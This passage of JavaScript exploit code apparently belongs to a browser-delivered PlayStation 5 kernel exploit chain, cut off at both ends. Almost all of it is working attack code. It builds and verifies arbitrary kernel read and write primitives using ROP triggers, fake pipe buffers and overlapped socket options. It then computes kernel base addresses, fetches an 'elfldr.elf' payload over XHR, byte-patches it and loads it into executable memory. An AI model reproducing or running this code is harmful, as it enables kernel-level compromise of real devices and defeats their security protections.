p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12OvrPtr = p12fdReadQ(p12rtOut);
p12KpTarget = p12KpMasterInp + 0xc0n; p12KpLen = 4;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000400000004n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KpTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 4); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12OvrTclass = stage_view.getUint32(p12rtOut, true);
p12OvrOk = (p12OvrPtr === (p12KpVictimInp + 0x10n) && p12OvrTclass === 0x13370000) ? 1 : 0;
probePost('p12esc2-pa-ovr', `ptr=0x${p12OvrPtr.toString(16)}|expect=0x${(p12KpVictimInp + 0x10n).toString(16)}|tclass=0x${hex32(p12OvrTclass)}|ok=${p12OvrOk}|k1=${k1Count}`);
// Validate SDK kernel_write via the overlapped sockets: write a test qword to our unused exploit pipe buffer +0x1800 and read it back with fake-pipe R/W
p12SdkTestTarget = p12fdPipeBuf + 0x1800n;
stage_write64(stage_view, 0x1D600, p12SdkTestTarget);
stage_view.setUint32(0x1D608, 0, true); stage_view.setUint32(0x1D60C, 0, true); stage_view.setUint32(0x1D610, 0, true);
stage_write64(stage_view, 0x1D640, 0x1122334455667788n); stage_view.setUint32(0x1D648, 0, true); stage_view.setUint32(0x1D64C, 0, true); stage_view.setUint32(0x1D650, 0, true);
p12_frame(105, p12CredSock6, 41, 46, stage.backing + 0x1D600, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12SdkSetM = stage_view.getInt32(RESULT_OFF, true);
p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D640, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12SdkSetV = stage_view.getInt32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12SdkTestTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12SdkTestVal = p12fdReadQ(p12rtOut);
p12SdkTestOk = (p12SdkSetM === 0 && p12SdkSetV === 0 && p12SdkTestVal === 0x1122334455667788n) ? 1 : 0;
probePost('p12esc2-sdk-rw', `target=0x${p12SdkTestTarget.toString(16)}|setM=${p12SdkSetM}|setV=${p12SdkSetV}|val=0x${p12SdkTestVal.toString(16)}|expect=0x1122334455667788|ok=${p12SdkTestOk}|k1=${k1Count}`);
// Validate SDK kernel_copyout path: write pipebuf headers via socket overlap to kpipe_addr/+12, then read(rwpipe[0]) kernel bytes
stage_view.setUint32(0x1D660, 0x40000000, true); stage_view.setUint32(0x1D664, 0x40000000, true); stage_view.setUint32(0x1D668, 0, true); stage_view.setUint32(0x1D66C, 0, true); stage_view.setUint32(0x1D670, 0, true);
stage_view.setUint32(0x1D680, 0x40000000, true); stage_write64(stage_view, 0x1D684, p12SdkTestTarget); stage_view.setUint32(0x1D68C, 0, true); stage_view.setUint32(0x1D690, 0, true);
stage_write64(stage_view, 0x1D600, p12KpPipeObj);
p12_frame(105, p12CredSock6, 41, 46, stage.backing + 0x1D600, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D660, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyOutW1 = stage_view.getInt32(RESULT_OFF, true);
stage_write64(stage_view, 0x1D600, p12KpPipeObj + 12n);
p12_frame(105, p12CredSock6, 41, 46, stage.backing + 0x1D600, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D680, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyOutW2 = stage_view.getInt32(RESULT_OFF, true);
stage_write64(stage_view, 0x1D6A0, 0n);
p12_frame(3, p12LdPipeRfd, stage.backing + 0x1D6A0, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyOutRv = stage_view.getInt32(RESULT_OFF, true);
p12CopyOutVal = p12fdReadQ(0x1D6A0);
p12CopyOutOk = (p12CopyOutW1 === 0 && p12CopyOutW2 === 0 && p12CopyOutRv === 8 && p12CopyOutVal === 0x1122334455667788n) ? 1 : 0;
probePost('p12esc2-sdk-copyout', `w1=${p12CopyOutW1}|w2=${p12CopyOutW2}|rv=${p12CopyOutRv}|val=0x${p12CopyOutVal.toString(16)}|expect=0x1122334455667788|ok=${p12CopyOutOk}|k1=${k1Count}`);
// Validate SDK kernel_copyin path: pipebuf flags.reserved=0x40000000 at kpipe, pbuf header at kpipe+12, then write(rwpipe[1]) magic
p12SdkTestTarget = p12fdPipeBuf + 0x1810n;
stage_view.setUint32(0x1D6B0, 0, true); stage_view.setUint32(0x1D6B4, 0, true); stage_view.setUint32(0x1D6B8, 0, true); stage_write64(stage_view, 0x1D6BC, 0x40000000n);
stage_view.setUint32(0x1D6D0, 0x40000000, true); stage_write64(stage_view, 0x1D6D4, p12SdkTestTarget); stage_view.setUint32(0x1D6DC, 0, true); stage_view.setUint32(0x1D6E0, 0, true);
stage_write64(stage_view, 0x1D600, p12KpPipeObj);
p12_frame(105, p12CredSock6, 41, 46, stage.backing + 0x1D600, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D6B0, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyInW1 = stage_view.getInt32(RESULT_OFF, true);
stage_write64(stage_view, 0x1D600, p12KpPipeObj + 12n);
p12_frame(105, p12CredSock6, 41, 46, stage.backing + 0x1D600, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(105, p12CredSock6B, 41, 46, stage.backing + 0x1D6D0, 20, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyInW2 = stage_view.getInt32(RESULT_OFF, true);
stage_write64(stage_view, 0x1D700, 0x8877665544332211n);
p12_frame(4, p12LdPipeWfd, stage.backing + 0x1D700, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12CopyInRv = stage_view.getInt32(RESULT_OFF, true);
p12KpTarget = p12SdkTestTarget; p12KpLen = 8;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KpTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12CopyInVal = p12fdReadQ(p12rtOut);
p12CopyInOk = (p12CopyInW1 === 0 && p12CopyInW2 === 0 && p12CopyInRv === 8 && p12CopyInVal === 0x8877665544332211n) ? 1 : 0;
probePost('p12esc2-sdk-copyin', `w1=${p12CopyInW1}|w2=${p12CopyInW2}|wrv=${p12CopyInRv}|val=0x${p12CopyInVal.toString(16)}|expect=0x8877665544332211|ok=${p12CopyInOk}|k1=${k1Count}`);
// Validate SDK kernel_get_fw_version raw syscall 649 and anonymous mmap used by kernel_dynlib_resolve
stage_write64(stage_view, 0x1D720, 0n);
p12_frame(649, 2, 8, stage.backing + 0x1D720, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12SdkObjMemRv = stage_view.getInt32(RESULT_OFF, true); p12SdkObjMemPtr = p12fdReadQ(0x1D720);
probePost('p12esc2-sdk-objmember', `rv=${p12SdkObjMemRv}|ptr=0x${p12SdkObjMemPtr.toString(16)}|k1=${k1Count}`);
p12_frame(477, 0, 0x4000, 3, 0x1002, -1n, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12SdkMmapA = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
if (p12SdkMmapA > 0x10000n && p12SdkMmapA < 0x800000000000n) {
 p12_frame(73, p12SdkMmapA, 0x4000, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12SdkMunmapRv = stage_view.getInt32(RESULT_OFF, true);
}
probePost('p12esc2-sdk-mmap', `a=0x${p12SdkMmapA.toString(16)}|munmapRv=${p12SdkMunmapRv}|k1=${k1Count}`);
p12LdMaster = p12CredSock6; p12LdVictim = p12CredSock6B;
p12KdataBase = 0xffffffff80ef0000n + p12fdSlide;
stage_view.setUint32(0x1D500, p12LdPipeRfd, true); stage_view.setUint32(0x1D504, p12LdPipeWfd, true);
stage_view.setUint32(0x1D510, p12LdMaster, true); stage_view.setUint32(0x1D514, p12LdVictim, true);
stage_view.setUint32(0x1D520, 0, true);
stage_write64(stage_view, 0x1D400 + 0x00, p12GetpidAddr);
stage_write64(stage_view, 0x1D400 + 0x08, BigInt(stage.backing + 0x1D500));
stage_write64(stage_view, 0x1D400 + 0x10, BigInt(stage.backing + 0x1D510));
stage_write64(stage_view, 0x1D400 + 0x18, p12KpPipeObj);
stage_write64(stage_view, 0x1D400 + 0x20, p12KdataBase);
stage_write64(stage_view, 0x1D400 + 0x28, BigInt(stage.backing + 0x1D520));
probePost('p12esc2-pa-ready', `lastWr=0x${p12KpRb.toString(16)}|args=0x${(stage.backing + 0x1D400).toString(16)}|getpid=0x${p12GetpidAddr.toString(16)}|rwpipe=${p12LdPipeRfd},${p12LdPipeWfd}|rwpair=${p12LdMaster},${p12LdVictim}|kpipe=0x${p12KpPipeObj.toString(16)}|kdata=0x${p12KdataBase.toString(16)}|slide=0x${p12fdSlide.toString(16)}|k1=${k1Count}`);
// Fetch elfldr.elf via sync XHR. Try several candidate paths so it works whether
// the page is served from the domain root or a subpath (e.g. GitHub Pages at
// /elnino/) — the relative candidates resolve against the page's directory. Use
// the first candidate that returns a real ELF (magic 7f 45 4c 46), so a 404 HTML
// page (which would also have a 200 on some hosts) is skipped, not mistaken for it.
p12ElfBin = ''; p12XhrStatus = 0; var p12ElfUrlUsed = '';
var p12ElfCandidates = ['elfldr.elf', './elfldr.elf', '/elfldr.elf', '../elfldr.elf'];
for (var p12Ci = 0; p12Ci < p12ElfCandidates.length; p12Ci++) {
  try {
    p12Xhr = new XMLHttpRequest();
    p12Xhr.open('GET', p12ElfCandidates[p12Ci], false);
    p12Xhr.overrideMimeType('text/plain; charset=x-user-defined');
    p12Xhr.send(null);
  } catch (p12Ce) { continue; }
  var p12Rt = p12Xhr.responseText || '';
  p12XhrStatus = p12Xhr.status;
  if (p12Rt.length > 0x1000 && p12Rt.charCodeAt(0) === 0x7f && p12Rt.charCodeAt(1) === 0x45 && p12Rt.charCodeAt(2) === 0x4c && p12Rt.charCodeAt(3) === 0x46) {
    p12ElfBin = p12Rt; p12ElfUrlUsed = p12ElfCandidates[p12Ci]; break;
  }
}
p12ElfRaw = new Uint8Array(p12ElfBin.length);
for (p12DumpI = 0; p12DumpI < p12ElfRaw.length; p12DumpI++) { p12XhrChar = p12ElfBin.charCodeAt(p12DumpI); p12ElfRaw[p12DumpI] = p12XhrChar >= 0xF780 ? (p12XhrChar - 0xF780 + 0x80) : (p12XhrChar & 0xff); }
probePost('p12esc2-elx-fetch', `url=${p12ElfUrlUsed || 'none'}|status=${p12XhrStatus}|len=${p12ElfRaw.length}|magic=${p12ElfRaw.length >= 4 ? (p12ElfRaw[0].toString(16) + p12ElfRaw[1].toString(16) + p12ElfRaw[2].toString(16) + p12ElfRaw[3].toString(16)) : 'NF'}|rx=0x${p12LdRx.toString(16)}|rw=0x${p12LdRw.toString(16)}`);
if (p12ElfRaw.length > 0x1000 && p12ElfRaw[0] === 0x7f && p12ElfRaw[1] === 0x45 && p12ElfRaw[2] === 0x4c && p12ElfRaw[3] === 0x46) {
 if (p12PatchMain) { p12ElfRaw[0x4000] = 0x31; p12ElfRaw[0x4001] = 0xc0; p12ElfRaw[0x4002] = 0xc3; }
 if (p12PatchStopInit) { p12ElfRaw[0x8a06] = 0xe9; p12ElfRaw[0x8a07] = 0x9d; p12ElfRaw[0x8a08] = 0xff; p12ElfRaw[0x8a09] = 0xff; p12ElfRaw[0x8a0a] = 0xff; }
 if (p12PatchStopKernel) { p12ElfRaw[0x875c] = 0x31; p12ElfRaw[0x875d] = 0xc0; p12ElfRaw[0x875e] = 0xe9; p12ElfRaw[0x875f] = 0x45; p12ElfRaw[0x8760] = 0x02; p12ElfRaw[0x8761] = 0x00; p12ElfRaw[0x8762] = 0x00; }
 if (p12PatchStopSyscall) { p12ElfRaw[0x874f] = 0x31; p12ElfRaw[0x8750] = 0xc0; p12ElfRaw[0x8751] = 0xe9; p12ElfRaw[0x8752] = 0x52; p12ElfRaw[0x8753] = 0x02; p12ElfRaw[0x8754] = 0x00; p12ElfRaw[0x8755] = 0x00; p12ElfRaw[0x8756] = 0x90; p12ElfRaw[0x8757] = 0x90; }
 p12ElfRes = p12BuildElfImage(p12ElfRaw, p12ElfBase, 0x80000);
 p12ElfCopyLen = 0x5e000;
 for (p12ElfCopyOff = 0; p12ElfCopyOff < p12ElfCopyLen; p12ElfCopyOff += 0x1000) {
  for (p12DumpI = 0; p12DumpI < 0x1000; p12DumpI++) stage_raw[0x1A000 + p12DumpI] = p12ElfRes.image[p12ElfCopyOff + p12DumpI];
  p12_frame(4, p12JxNewWfd, stage.backing + 0x1A000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12ElfWr2 = stage_view.getUint32(RESULT_OFF, true);
  p12_frame(3, p12JxNewRfd, p12ElfDstNum + p12ElfCopyOff, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12ElfRd2 = stage_view.getUint32(RESULT_OFF, true);
 }
 p12ElfEntryNum = p12ElfRes.entry;
 probePost('p12esc2-elx-loaded', `entry=0x${p12ElfRes.entry.toString(16)}|bias=0x${p12ElfRes.bias.toString(16)}|base=0x${p12ElfBase.toString(16)}|dst=0x${p12ElfDstNum.toString(16)}|rwx=${p12ElfUseRwx}|mainRet=${p12PatchMain}|stopSys=${p12PatchStopSyscall}|stopKernel=${p12PatchStopKernel}|stopInit=${p12PatchStopInit}|img=0x${p12ElfRes.image.length.toString(16)}|copied=0x${p12ElfCopyLen.toString(16)}|wr=0x${hex32(p12ElfWr2)}|rd=0x${hex32(p12ElfRd2)}|k1=${k1Count}`);
}
// Inspect candidate kernel pointers in primary module record (first 0x40 bytes of each object)
if (!window.__PS5_FAST_BOOT) {
p12DynReadTarget = p12fdReadQ(0x180B0);
if (p12FdOk(p12DynReadTarget)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-b0', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-b0', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
p12DynReadTarget = p12fdReadQ(0x180C8);
if (p12FdOk(p12DynReadTarget)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-c8', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-c8', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
p12DynReadTarget = p12fdReadQ(0x180D0);
if (p12FdOk(p12DynReadTarget)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-d0', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-d0', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
p12DynReadTarget = p12fdReadQ(0x18120);
if (p12FdOk(p12DynReadTarget)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-120', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-120', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
p12DynReadTarget = p12fdReadQ(0x18130);
if (p12FdOk(p12DynReadTarget)) {
